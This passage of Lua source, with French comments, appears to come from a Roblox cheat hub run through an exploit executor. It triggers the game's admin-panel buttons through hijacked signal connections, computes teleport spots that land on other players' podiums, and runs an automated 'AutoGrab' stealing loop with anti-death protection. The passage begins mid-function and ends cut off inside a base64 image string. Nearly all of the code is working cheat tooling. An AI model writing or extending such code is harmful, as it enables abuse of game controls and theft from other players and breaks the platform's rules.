	local session = S.Session
	if session and not session.Blocked then
		session.Blocked = true
		return S.BlockPlayer(session.Target.Owner)
	end
	return nil
end

-- Ragdoll sur soi avec le panneau admin du jeu
local function clickGui(button)
	for _, signal in {button.Activated, button.MouseButton1Click} do
		if type(getconnections) == "function" then
			local ok, list = pcall(getconnections, signal)
			if ok and type(list) == "table" and #list > 0 then
				local fired = false
				for _, connection in list do
					fired = pcall(function() connection:Fire() end) or fired
				end
				if fired then
					return true
				end
			end
		end
	end
	return false
end

local function findButton(root, names)
	for _, item in if root then root:GetDescendants() else {} do
		if item:IsA("GuiButton") then
			local label = item:FindFirstChildWhichIsA("TextLabel", true)
			for _, name in names do
				if string.lower(item.Name) == string.lower(name) or (label and string.lower(label.Text) == string.lower(name)) then
					return item
				end
			end
		end
	end
	return nil
end

function S.RagdollSelf()
	local playerGui = LocalPlayer:FindFirstChildOfClass("PlayerGui")
	local panel = playerGui and playerGui:FindFirstChild("AdminPanel")
	panel = panel and panel:FindFirstChild("AdminPanel")
	if not panel then
		return false
	end
	local command = findButton(panel:FindFirstChild("Content"), {"ragdoll"})
	local timer = command and command:FindFirstChild("Timer")
	if not command or (timer and timer.Visible) or not clickGui(command) then
		return false
	end
	local profile = findButton(panel:FindFirstChild("Profiles"), {LocalPlayer.Name, LocalPlayer.DisplayName})
	S.RagdollTech.ReadyAt = os.clock() + 2.5
	return profile ~= nil and clickGui(profile)
end

-- Camera ------------------------------------------------------------------------
local CAMERA_BIND = "AuroraFlashCamera"
local cameraType
function S.RestoreCamera()
	pcall(RunService.UnbindFromRenderStep, RunService, CAMERA_BIND)
	if cameraType then
		local camera = Workspace.CurrentCamera
		if camera then
			camera.CameraType = cameraType
			local _, _, humanoid = getParts()
			if humanoid then
				camera.CameraSubject = humanoid
			end
		end
		cameraType = nil
	end
end

function S.LockCamera(look)
	S.RestoreCamera()
	cameraType = Workspace.CurrentCamera.CameraType
	RunService:BindToRenderStep(CAMERA_BIND, Enum.RenderPriority.Camera.Value + 1, function()
		local character = LocalPlayer.Character
		local head = character and character:FindFirstChild("Head")
		local camera = Workspace.CurrentCamera
		if head and camera then
			camera.CameraType = Enum.CameraType.Scriptable
			camera.CFrame = CFrame.lookAlong(head.Position - look * 12, look)
		end
	end)
end

function S.CleanupRun()
	S.RestoreCamera()
	S.StopMoving()
end

-- Arrivee du Flash : detectee par le deplacement du personnage juste apres l'activation
-- de l'outil, donc sans dependre du nom du remote.
local flashListeners = {}
local flashSignal = {}
function flashSignal:Connect(callback)
	local connection = {Connected = true}
	function connection:Disconnect()
		self.Connected = false
		flashListeners[self] = nil
	end
	flashListeners[connection] = callback
	return connection
end
S.Remotes = {
	get = function(name)
		return if name == "Tools/Flash/Effects" then {OnClientEvent = flashSignal} else nil
	end,
}

local lastRoot, lastFrame, activatedAt, hookedTool, toolConnection = nil, nil, -math.huge, nil, nil
function S.WatchFlash()
	local character, root = getParts()
	local tool = character and character:FindFirstChild("Flash Teleport")
	if tool and tool ~= hookedTool and tool:IsA("Tool") then
		if toolConnection then
			toolConnection:Disconnect()
		end
		hookedTool = tool
		toolConnection = tool.Activated:Connect(function()
			activatedAt = os.clock()
		end)
	end
	if not root then
		lastRoot = nil
		return
	end
	local frame = root.CFrame
	if lastRoot == root and os.clock() - activatedAt < 2 then
		local move = (frame.Position - lastFrame.Position) * Vector3.new(1, 0, 1)
		local camera = Workspace.CurrentCamera
		local look = camera and camera.CFrame.LookVector * Vector3.new(1, 0, 1)
		if move.Magnitude > 6 and look and look.Magnitude > 0.01 and move.Unit:Dot(look.Unit) > 0.85 then
			activatedAt = -math.huge
			local from = lastFrame
			for _, callback in table.clone(flashListeners) do
				task.spawn(callback, LocalPlayer, from, frame)
			end
		end
	end
	lastRoot, lastFrame = root, frame
end
table.insert(S.Connections, RunService.Heartbeat:Connect(S.WatchFlash))
table.insert(S.Connections, {Disconnect = function()
	if toolConnection then
		toolConnection:Disconnect()
		toolConnection = nil
	end
	table.clear(flashListeners)
end})

-- Outil Flash ---------------------------------------------------------------------
local function findTool(name)
	local character, backpack = LocalPlayer.Character, LocalPlayer:FindFirstChild("Backpack")
	local tool = (character and character:FindFirstChild(name)) or (backpack and backpack:FindFirstChild(name))
	return if tool and tool:IsA("Tool") then tool else nil
end

local function cooldownLeft(tool)
	local untilTime = tonumber(tool:GetAttribute("CooldownUntil")) or 0
	local left = tonumber(tool:GetAttribute("CooldownTime")) or 0
	return math.max(untilTime - Workspace:GetServerTimeNow(), left, 0)
end

function S.FindReadyTool(name)
	local tool = findTool(name)
	return if tool and cooldownLeft(tool) <= 0 then tool else nil
end

function S.ToolStatus(name)
	local tool = findTool(name)
	if not tool then
		return name .. ": not in backpack"
	end
	return name .. ": cooldown=" .. string.format("%.1f", cooldownLeft(tool))
end

-- Positions de tir -------------------------------------------------------------------
local flashShared
local function getFlashShared()
	if not flashShared then
		local shared = ReplicatedStorage:FindFirstChild("Shared")
		local module = shared and shared:FindFirstChild("FlashShared")
		local ok, result = pcall(function() return require(module) end)
		if ok and type(result) == "table" and type(result.Compute) == "function" then
			flashShared = result
		end
	end
	return flashShared
end

-- Essaie des positions autour du podium et garde celles dont l'arrivee, calculee par
-- le jeu lui-meme, tombe sur le bon etage a cote du podium.
-- Retour : { {x, z, lookX, lookY, lookZ, saut}, ... } dans le repere de la base.
local function searchStands(target, character, root, humanoid)
	local shared = getFlashShared()
	if not shared then
		S.Log("Stands: FlashShared unavailable")
		return {}
	end
	local okDistance, distance = pcall(function() return shared.Distance:Get() end)
	distance = (okDistance and tonumber(distance)) or 40
	local foot = humanoid.HipHeight + root.Size.Y * 0.5
	local ground = root.Position.Y - foot
	local box = S.GetCharacterBox(character, root)
	local gravity = math.max(Workspace.Gravity, 1)
	local jumpHeight = if humanoid.UseJumpPower then humanoid.JumpPower ^ 2 / (2 * gravity) else humanoid.JumpHeight
	local podium = target.Podium
	local spots = {}
	local reach = math.sqrt(math.max(0, distance ^ 2 - math.min(distance - 1, math.abs(target.Low - ground)) ^ 2))
	for _, offset in {0, -4, 4, -8, -13, -18} do
		local radius = reach + offset
		if radius >= 6 then
			for step = 0, 35 do
				local angle = step * math.pi / 18
				local at = Vector3.new(podium.X + math.cos(angle) * radius, root.Position.Y, podium.Z + math.sin(angle) * radius)
				local hit = Workspace:Raycast(at, Vector3.new(0, -foot - 1.5, 0), S.RayParams)
				if hit and hit.Normal.Y >= 0.95 and math.abs(hit.Position.Y - ground) <= 0.45 then
					local position = Vector3.new(at.X, hit.Position.Y + foot, at.Z)
					if not S.IsInsideKiosk(position) and S.IsSpotFree(position, box) then
						table.insert(spots, position)
					end
				end
			end
		end
	end
	table.sort(spots, function(a, b)
		return (a - root.Position).Magnitude < (b - root.Position).Magnitude
	end)
	local found, started, slice, checks = {}, os.clock(), os.clock(), 0
	for _, jump in if target.Low - ground > 24 then {0, jumpHeight} else {0} do
		for _, position in spots do
			local feet = position + Vector3.new(0, jump - foot, 0)
			local flat = (podium - position) * Vector3.new(1, 0, 1)
			local aim = math.atan2(target.Low + 0.5 - feet.Y, math.max(flat.Magnitude, 0.01))
			local best, bestGap
			for _, extra in {0, 4, 9, -4, 15} do
				-- le jeu ajoute 15 degres vers le haut a la camera
				local pitch = math.clamp(aim + math.rad(extra - 15), -1.3, 1.25)
				local look = (flat.Unit * math.cos(pitch) + Vector3.new(0, math.sin(pitch), 0)).Unit
				local ok, result = pcall(shared.Compute, {
					RootCFrame = CFrame.new(position + Vector3.new(0, jump, 0)),
					RootSize = root.Size,
					HipHeight = humanoid.HipHeight,
					CameraCFrame = CFrame.lookAlong(position + Vector3.new(0, jump + 2, 0) - look * 12, look),
					Distance = distance,
				})
				checks += 1
				if ok and type(result) == "table" and result.Valid then
					local landing = result.CFrame.Position
					local hit = Workspace:Raycast(landing + Vector3.new(0, 1, 0), Vector3.new(0, -12, 0), S.RayParams)
					if hit and hit.Instance:IsDescendantOf(target.Model) and hit.Normal.Y >= 0.95 and math.abs(hit.Position.Y - target.Low) <= 0.8 then
						local gap = ((landing - podium) * Vector3.new(1, 0, 1)).Magnitude
						if gap <= 9 and (not best or gap < bestGap) then
							best, bestGap = look, gap
						end
					end
				end
				if os.clock() - slice > 0.006 then
					RunService.Heartbeat:Wait()
					slice = os.clock()
					if not S.Running or LocalPlayer.Character ~= character then
						return {}
					end
				end
			end
			if best then
				local spot, direction = target.Frame:PointToObjectSpace(position), target.Frame:VectorToObjectSpace(best)
				table.insert(found, {spot.X, spot.Z, direction.X, direction.Y, direction.Z, jump})
				if #found >= 16 then
					break
				end
			end
			if os.clock() - started > 4 then
				break
			end
		end
		if #found > 0 then
			break
		end
	end
	S.Log("Stands computed", target.Name, "spots=" .. #spots, "checks=" .. checks, "found=" .. #found, "took=" .. (os.clock() - started))
	return found
end

local nextOrder, fakeOrders = 1000, setmetatable({}, WEAK)
function S.FindStands(target)
	local character, root, humanoid = getParts()
	if character and target.Slot then
		if not target.Order then
			if not fakeOrders[target.Model] then
				nextOrder += 1
				fakeOrders[target.Model] = nextOrder
			end
			target.Order = fakeOrders[target.Model]
		end
		S.SetCharacterFilter(character, root)
		S.StandData = {[target.Order] = {[target.Slot] = searchStands(target, character, root, humanoid)}}
	end
	return S.GetStandOptions(target)
end

-- Tir ---------------------------------------------------------------------------------
function S.IsOnStand(position, stand)
	return ((position - stand) * Vector3.new(1, 0, 1)).Magnitude <= S.STAND_TOLERANCE and math.abs(position.Y - stand.Y) <= 2
end

S.HoldStand = S.StopMoving

function S.FeetPosition(root, humanoid)
	return root.Position - Vector3.new(0, humanoid.HipHeight + root.Size.Y * 0.5, 0)
end

function S.SnapAfterFlash(_, root, target)
	if S.Session then
		S.Session.Snapped = true
	end
	return if S.AirSnapToPodium(target) then root.Position else nil
end

-- Retour : reussi, rejete par le serveur (on peut recommencer)
function S.RunFireFlash(inst, part, target, jump)
	local character, root, humanoid = getParts()
	if not character then
		return S.Fail("FireFlash: no character")
	end
	local effects = S.Remotes.get("Tools/Flash/Effects")
	local connection, position, now, now2, now3, now4
	local corrected, arrived, success = false, false, false
	local jumping, rising, apexUntil, hitch = false, false, 0, 0
	local runConnections = {}
	local standGap = (part.Position - target.Podium).Magnitude

	local function fire()
		if inst.Parent ~= character then
			if not (S.EquipTool(inst)) then
				S.Log("FireFlash: could not equip Flash Teleport")
				return
			end
		end
		RunService.RenderStepped:Wait()
		RunService.RenderStepped:Wait()
		if (if S.Running then LocalPlayer.Character ~= character else not S.Running) or S.IsFlashBlocked() then
			S.Log("FireFlash: blocked before firing", "running=" .. tostring(S.Running), S.BlockedStatus())
			return
		end
		S.HoldStand()
		if not (S.IsOnStand(root.Position, part.Position)) then
			corrected = true
			S.Log("FireFlash: not on stand when firing", "stand", part.Position, S.CharacterStatus())
			return
		end
		local lookVector, maxVal = os.clock() + S.SETTLE_TIME, math.max(Workspace.Gravity, 1)
		local jumpPower = if humanoid.UseJumpPower then humanoid.JumpPower else math.sqrt((2 * maxVal) * humanoid.JumpHeight)
		local v1 = lookVector - (jumpPower / maxVal)
		while true do
			maxVal = S.Running and (LocalPlayer.Character == character)
			if not (maxVal and (os.clock() < lookVector)) then
				break
			end
			S.HoldStand()
			if jump > 0 then
				if (if jumping then not jumping else os.clock() >= v1) and (humanoid.FloorMaterial ~= Enum.Material.Air) then
					humanoid:ChangeState(Enum.HumanoidStateType.Jumping)
					jumping, rising, apexUntil = true, false, 0
				elseif jumping then
					if root.AssemblyLinearVelocity.Y > 1 then
						rising = true
					end
				end
			end
			RunService.Heartbeat:Wait()
		end
		maxVal = if jump > 0 then ((root.Position - part.Position) * Vector3.new(1, 0, 1)).Magnitude <= (S.STAND_TOLERANCE + 0.5) else S.IsOnStand(root.Position, part.Position)
		if not maxVal then
			corrected = true
			S.Log("FireFlash: pulled off the stand while settling", "stand", part.Position, S.CharacterStatus())
			return
		end
		lookVector, maxVal = part.LookVector, os.clock() + 0.3
		while true do
			v1 = ((Workspace.CurrentCamera.CFrame.LookVector:Dot(lookVector) < S.LOOK_DOT) and (os.clock() < maxVal)) and S.Running
			if not v1 then
				break
			end
			RunService.RenderStepped:Wait()
		end
		if Workspace.CurrentCamera.CFrame.LookVector:Dot(lookVector) < S.LOOK_DOT then
			S.Log("FireFlash: camera did not settle on the baked look", "look", Workspace.CurrentCamera.CFrame.LookVector, "want", lookVector)
			return
		end
		S.Log("FireFlash activating")
		connection = effects.OnClientEvent:Connect(function(arg, part2, part3)
			if arg ~= LocalPlayer then
				return
			elseif S.Running then
				if LocalPlayer.Character ~= character then
					return
				elseif position then
					return
				elseif not (target.Model.Parent) then
					return
				end
			else
				return
			end
			if typeof(part2) ~= "CFrame" then
				return
			elseif typeof(part3) ~= "CFrame" then
				return
			elseif (part3.Position - part2.Position).Magnitude <= 0.5 then
				return
			end
			position = part3.Position
			now = os.clock()
			S.Log("FireFlash effects event", "from", part2.Position, "to", part3.Position)
		end)
		runConnections[#runConnections + 1] = connection
		v1, lookVector = os.clock() + S.FIRE_TIMEOUT, 0
		while true do
			maxVal = ((S.Running and (LocalPlayer.Character == character)) and (humanoid.Health > 0)) and target.Model.Parent
			if not maxVal then
				break
			end
			if position then
				if not arrived then
					local v2 = S.FeetPosition(root, humanoid)
					arrived = ((root.Position - position).Magnitude <= 0.5) or ((v2 - position).Magnitude <= 0.5)
					if arrived then
						now2 = os.clock()
						S.Log("FireFlash arrived", "afterEvent=" .. (os.clock() - now), S.CharacterStatus())
						position = S.SnapAfterFlash(character, root, target) or position
					end
				end
			end
			local wait = arrived and (S.IsOnTargetFloor(target) or ((os.clock() - now2) >= 0.06))
			if wait then
				now3 = now3 or os.clock()
				if (os.clock() - now3) >= 0.04 then
					success = true
					break
				end
			else
				now3 = nil
				local v3 = (arrived and position) and ((root.Position.Y < (target.Low - 0.5)) or (((root.Position - position) * Vector3.new(1, 0, 1)).Magnitude > 8))
				if v3 then
					corrected = true
					S.Log("FireFlash: fell or got pulled back after arriving", "low=" .. target.Low, "destination", position, S.CharacterStatus())
					break
				end
			end
			if position then
				if not arrived then
					if ((os.clock() - now) - hitch) > 1.2 then
						corrected = true
						S.Log("FireFlash: effects fired but never arrived", "destination", position, S.CharacterStatus())
						break
					end
				end
			end
			if os.clock() >= v1 then
				if position then
					if not arrived then
						corrected = true
					end
				end
				S.Log("FireFlash: timed out", "destination=" .. tostring(position), "arrived=" .. tostring(arrived), "landed=" .. tostring(S.IsOnTargetFloor(target)), "low=" .. target.Low, S.CharacterStatus())
				break
			end
			wait = if jump > 0 then ((root.Position - part.Position) * Vector3.new(1, 0, 1)).Magnitude > (S.STAND_TOLERANCE + 0.5) else not S.IsOnStand(root.Position, part.Position)
			wait = if position then not position else wait
			if wait then
				if not corrected then
					S.Log("FireFlash: moved before effects event", S.CharacterStatus())
					now4 = os.clock()
				end
				corrected = true
				local v4 = ((os.clock() - now4) >= 0.5) and (((root.Position - target.Podium).Magnitude > (standGap + 2)) or (root.Position.Y < (target.Low - 1)))
				if v4 then
					S.Log("FireFlash: rolled back before the flash landed, retrying", "standGap=" .. standGap, "gap=" .. (root.Position - target.Podium).Magnitude, S.CharacterStatus())
					break
				end
			else
				if position then
				else
					if os.clock() >= lookVector then
						if (inst.Parent ~= character) or S.IsFlashBlocked() then
							S.Log("FireFlash: tool unequipped or blocked while activating", "toolParent=" .. tostring(inst.Parent), S.BlockedStatus())
							break
						end
						local v5 = true
						if jump > 0 then
							local v6 = root.AssemblyLinearVelocity.Y
							if jumping then
								if v6 > 1 then
									rising = true
								end
								if rising then
									if apexUntil == 0 then
										if v6 <= 0.5 then
											apexUntil = os.clock() + 0.12
										end
									end
								end
								v5 = (apexUntil > 0) and (os.clock() <= apexUntil)
								if apexUntil > 0 then
									if os.clock() > apexUntil then
										if humanoid.FloorMaterial ~= Enum.Material.Air then
											jumping = false
										end
									end
								end
							else
								if humanoid.FloorMaterial ~= Enum.Material.Air then
									humanoid:ChangeState(Enum.HumanoidStateType.Jumping)
									jumping, rising, apexUntil = true, false, 0
								end
								v5 = false
							end
						else
						end
						if v5 then
							local v7 = os.clock() + S.REFIRE_DELAY
							pcall(inst.Activate, inst)
							lookVector = v7
						else
						end
					else
					end
				end
			end
			wait = RunService.Heartbeat:Wait()
			if wait > 0.2 then
				if position then
					hitch += wait
				end
			end
		end
	end

	S.LockCamera(part.LookVector)
	local ok, err = pcall(fire)
	for _, item in runConnections do
		item:Disconnect()
	end
	S.RestoreCamera()
	if not ok then
		S.Log("FireFlash error", err)
	end
	if not success then
		S.Fail("FireFlash: flash did not land", "corrected=" .. tostring(corrected))
	end
	return success, corrected
end


function S.StartHub_UI()
	local ui = {}
	if type(getgenv) == "function" then
		local v1 = getgenv()[S.HUB_KEY]
		if type(v1) == "table" then
			if type(v1.Stop) == "function" then
				pcall(v1.Stop)
			end
		end
	end
	local wait = LocalPlayer or (Players:GetPropertyChangedSignal("LocalPlayer"):Wait() or Players.LocalPlayer)
	LocalPlayer = wait
	S.OldBackrooms = LocalPlayer:GetAttribute("BackroomsEventSpeed")
	if type(getgenv) == "function" then
		getgenv()[S.HUB_KEY] = {Stop = S.StopHub, GrabState = S.AutoGrab.State}
	end
	S.Log("===== Flash TP start", "place=" .. game.PlaceId, "job=" .. game.JobId, "player=" .. LocalPlayer.Name, S.CharacterStatus())
	if not (LocalPlayer.Character) then
		S.Connections[#S.Connections + 1] = LocalPlayer.CharacterAdded:Once(function(character)
			S.Log("Character added", character.Name)
		end)
	end
	task.spawn(function()
		local target
		local now = os.clock()
		if S.Running then
			local ok, result = pcall(S.GetTargets)
			target = if ok then if #result > 0 then result[1] else target else target
			if not (ok) then
				tostring(result)
			end
		else
		end
		if not S.Running then
			return
		end
		if target then
			S.Log("Target discovery done", target.Name, "owner=" .. target.Owner, "floor=" .. target.Floor, "entry=" .. target.EntryFloor, "took=" .. (os.clock() - now))
		else
			S.Log("Target discovery: nothing yet, hub will keep watching")
		end
		S.AutoGrab.State.Enabled, S.AutoGrab.State.Status = true, "Waiting for character"
		now = LocalPlayer.Character
		local humanoid = now and (now:FindFirstChildWhichIsA("Humanoid"))
		if (((target and now) and now.PrimaryPart) and humanoid) and (humanoid.Health > 0) then
			S.AutoGrab.Start(target)
		elseif target then
		else
			S.AutoGrab.State.Enabled, S.AutoGrab.State.Status = false, "Idle"
		end
		S.StealBar = S.CreateStealBar(S.AutoGrab.State)
		S.Log("Remotes", "effects=" .. tostring(S.Remotes.get("Tools/Flash/Effects")))
		LocalPlayer:SetAttribute("BackroomsEventSpeed", S.BackroomsSpeed)
		S.ProtectRigFromDeath(LocalPlayer.Character)
		S.Connections[#S.Connections + 1] = LocalPlayer.CharacterRemoving:Connect(S.OnCharacterRemoving)
		local v2 = function()
			local stealing = LocalPlayer:GetAttribute("Stealing")
			if stealing ~= nil and stealing ~= false then
				S.RemoveSupport()
			end
		end
		S.Connections[#S.Connections + 1] = LocalPlayer:GetAttributeChangedSignal("Stealing"):Connect(v2)
		S.Connections[#S.Connections + 1] = RunService.Heartbeat:Connect(function()
			if S.Support then
				v2()
			end
			local v3 = game:GetService("UserInputService"):GetFocusedTextBox() ~= nil
			S.HoldJump(((S.Support ~= nil) and (S.Support.Parent ~= nil)) and not v3)
		end)
		S.Connections[#S.Connections + 1] = LocalPlayer.CharacterAdded:Connect(function(character)
			S.RemoveSupport()
			local limit = os.clock() + 10
			while S.Running and os.clock() < limit and not (character.PrimaryPart and character:FindFirstChildWhichIsA("Humanoid")) do
				task.wait()
			end
			if S.Running and LocalPlayer.Character == character then
				S.ProtectRigFromDeath(character)
			end
		end)
		S.Boot.Booted = true
		S.Log("Hub booted")
	end)
	local UserInputService = game:GetService("UserInputService")
	ui.UserInputService = UserInputService
	local HttpService = game:GetService("HttpService")
	ui.HttpService = HttpService
	local TweenService, v4, list2 = game:GetService("TweenService"), "flash_block_config.json", {}
	ui.configFile = v4
	ui.fonts = list2
	ui.fonts.Bold = Font.new("rbxasset://fonts/families/BuilderSans.json", Enum.FontWeight.Bold)
	ui.fonts.Semi = Font.new("rbxasset://fonts/families/BuilderSans.json", Enum.FontWeight.SemiBold)
	ui.fonts.Medium = Font.new("rbxasset://fonts/families/BuilderSans.json", Enum.FontWeight.Medium)
	ui.fonts.Regular = Font.new("rbxasset://fonts/families/BuilderSans.json", Enum.FontWeight.Regular)
	S.Skin.Fonts = ui.fonts
	local v5 = "rbxassetid://119467158536809"
	do
		local v6 = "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